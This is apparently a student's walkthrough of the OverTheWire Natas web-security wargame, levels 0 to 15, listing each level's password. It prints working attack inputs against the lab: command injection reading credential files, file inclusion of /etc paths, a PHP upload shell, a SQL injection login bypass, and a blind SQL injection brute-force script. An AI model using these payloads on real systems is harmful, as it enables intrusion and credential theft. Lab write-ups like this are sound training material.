## Level 0 
In this level i typed the given url in my browser\
And logged in using the given credentials\
And after i inspected the web page using the inspect 
Method I found the password
### The password for natas1 is scfWG6qNEIdzqVyfRwEGXyNUfFZkZeQ7

## Level 0->1
In this level i used the given url and logged in using the username given\
And password got in the previous level.\
Here it told that right clicking is blocked so\
I used the command ctr + shift + I to unlock the developer option\
From there i went to the elements center and found the password.
### The password for natas2 is vsDOxoXyq3wckCP1ZmTZ71ngIA606odB

## Level 1->2
In this level also i have used the same method to find the flag.\
That is ctr + shift + I to unlock the developer option and check for it.\
There i saw a image file whose source is like files/pixel.org \
Which means there is a files folder where somthing can be stored\
But i dint find any other files in the files folder so i have changed the url a bit\
That is http://natas2.natas.labs.overthewire.org/files/ and i found a txt file named users.txt.
### And found the password for natas3 K30JrSRHzjxq3paUQuwozY4MNvmNFyhI

## Level 2->3
After logging in i opened the developer tools and found a clue that\
No more information leaks!! Not even Google will find it this time...\
Here this clue means Google uses crawlers, and websites commonly use \
robots.txt to give crawlers instructions.\
So after modifing the url a bit thaat is http://natas3.natas.labs.overthewire.org/robots.txt  \
I got another clue that is User-agent: * Disallow: /s3cr3t/ which means\
there can be somthing in that folder\
and i have used url http://natas3.natas.labs.overthewire.org/robots.txt \
to get the password.
### The password for natas4 is JDrPnuZAKyl6MkiqQGFIddrqpvgOASth

## Level 3->4
In this level the main gole is to change the responce header and by doing \
that we can get our flag. So first i opened the developer page and went to \
network page and checked the header option.There i find **Referer: \ 
http://natas4.natas.labs.overthewire.org/** and i have sent a new request\
Modifying the Referer header.\
For re sending the request i have used `curl` method 
```
curl -u natas4:JDrPnuZAKyl6MkiqQGFIddrqpvgOASth \
-H "Referer: http://natas5.natas.labs.overthewire.org/" \
http://natas4.natas.labs.overthewire.org/
```
And the response i got as
```
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas4", "pass": "JDrPnuZAKyl6MkiqQGFIddrqpvgOASth" };</script></head>
<body>
<h1>natas4</h1>
<div id="content">

Access granted. The password for natas5 is e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M
<br/>
<div id="viewsource"><a href="index.php">Refresh page</a></div>
</div>
</body>
</html>
```
### The password for natas5 is e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M

## Level 4->5
In this we need to know about **cookies** and their Manipulation\
So in short cookie is a small piece of data that a website stores \
in your browser to remember information about you.\
So we need to change it in this level so we need to go to developer \
tools and change the cookie value from 0 to 5 and we can get the password
### The password for natas6 is 7mhjtShJAcld2NYbKHEadnhEwRn2P8VT

## Level 5->6
In this level we need to send a secret code to get the password\
First there is an option as *View Sourcecode* after checking it \
i found an file path as **include "includes/secret.inc";** this means\
There is an other path associated with this level so i added this path\
to the website and i got the secret code and i got the flag.
### The password for natas7 is B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0

## Level 6->7 
In this level after i login i found two links home and about \
When i checked the source code for the about page i found this\
**hint: password for webuser natas8 is in /etc/natas_webpass/natas8** \
We need to add this path to the url to get the password
```
http://natas7.natas.labs.overthewire.org/index.php?page=/etc/natas_webpass/natas8
```
### The password for natas8 is  ugXL95KQmUAJJj6bMezOlBNDyI9Imwkc 

## Level 7->8
In this level when i login i found a link as **View source code**\
In source code i found a php code, Which converts the input secret\
to a encoded code and we know that code  **3d3d516343746d4d6d6c31566956336**\
And their the important line of code is :
```
function encodeSecret($secret) {
    return bin2hex(strrev(base64_encode($secret)));
}

```
Here this code first decodes the input using **base64 encoder** and\
and then using **strrev** function it is reversed and then converted \
to hexadecimal using **bin2hex** function and we need to decode and \
find the secret by using the reverse process we can get the secret\
First we need to convert hex to text then reverse the string and \
decode using base64 decoder and the secret i got is **oubWYf2kBq**
### The password for natas9 is UdxmI27dTaXmnd1rxKQTfws6jihTdcQ9 

## Level 8->9
In this level after login i found a link as **View source code**\
In source code i found a php code, which searches an entered word\
and here in this code i found a vulnerability that is the user \
is getting a direct access to the command shell and he can modify it\
here i entered **; cat /etc/natas_webpass/natas10 #** \
here ; is used to enter multiple commands and cat  will display \
the password of the natas level 10 and # makes other line of code as\
comments here after submitting and i got the password 
### The password for natas10 is EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv

## Level 9->10
In this level after login i found a link as **View source code**\
In source code i found a php code, which searches an entered word\
But in this level special characters are avoided that is **; | &** \
here we need to use other methods such as .* which is used to search every line\
and when i entered **. * /etc/natas_webpass/natas11 #** In this command\
The .* searches every line/character and we have given a file path\
and # makes everything as comment and i got the password
### The password for natas11 is VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd

## Level 10->11
In this level after login i checked the source code and found\
That the value for showing the password is given by default as no\
we need to change it using the cookie method, first we need to copy\
the value of the cookie and decode it using url decode, base64 decode \
and last repeated xor decryption and we will get a value that is\
``` EGAgHwQ1IxYYMSQYGSZxTUk7NgRJbnEVDCE8GwQwcU1JYTURDSQ1EUk ```\
and by changing the cookie value to the above value we will get the password
### The password for natas12 is EAGkE8uzFTxeoTT2mMst9Xy7PX6guEng

## Level 11->12
In this level we will get a interface to upload a jpeg file but \
after uploading we will get a file location and it will show the \
uploaded picture, here we can use this method to run php code to\
get the password for the next level, by modifying the file extension\
first we need to write a php script that is
```                                               
<?php
echo file_get_contents("/etc/natas_webpass/natas13");
?>
```
then we need to modify the extension in the web page and upload \
then by clicking the file we can see the password
### The password for natas13 is g8ba0olAzaSJuyS4gnmbdVVigAICLG1k

## Level 12->13
This level is same as previous level with increased level of security\
in this the code we can see a line as 
```
else if (! exif_imagetype($_FILES['uploadedfile']['tmp_name'])) {
        echo "File is not an image";}
```
Here **exif_imagetype** checks the starting bytes of the uploaded image\
To over come this security level we need to add a valid image bytes\
such as **GIF87a** and if we continue with the same process as\
the before level we will get the password 
### The password for natas14 is A0xXu2x9FW8rb8OSQ4ei6n5VBbLUz8h8 

## Level 13->14
In this level we need to perform sql injection to login \
here we can use the basic syntax of sql injection that is\
```
" OR 1=1 #
```
According to the given code from the sourcecode option\
```
    $query = "SELECT * from users where username=\"".$_REQUEST["username"]."\" and password=\"".$_REQUEST["password"]."\"";
```
therefore the " will close the username section but for making the \
condition true we are using OR 1=1 which is true and OR will make the \
The function to take the 1=1 as the checking condition and at last\
the # makes the next password query as an comment and will avoid \
And we can successfully login and get the password.
### The password for natas15 is GB6USCJYJjwLyYhZUNkE1NwDueiTow6g

## Level 14->15
In this level we can see a username option to write and if we type\
**natas16** it is showing **userexists** if else **user does not exist**\
so by this we can say that we are able to get only two out puts \
either user exists or not, and the vulnerability in this level is Boolean based\
SQL injection, which means we need to figure out the password by brute forcing \
the entries so for that we can use python to try massive no of combiinations\
and get the password for that i have used the script:
```
import requests


url = "http://natas15.natas.labs.overthewire.org/"

username = "natas15"
password = "GB6USCJYJjwLyYhZUNkE1NwDueiTow6g"

characters = "ABCDEFGHHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"

session = requests.Session()
session.auth = (username, password)            # Starts the session with the given 
                                               # Username and password
found = ""

while True:
    for char in characters:

        test = found + char

        payload = (                                       # The input used to check the  
            f'natas16" AND password LIKE BINARY "{test}%' # combinations of the password
        )

        response = session.get(            # Sends a get request
            url,
            params={"username": payload}
        )

        if "This user exists" in response.text:  # checks the responce
            found += char
            print("Found:", found)
            break

    else:
        break

print("Recovered password:", found)
```
### The password for natas16 is Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3Gb
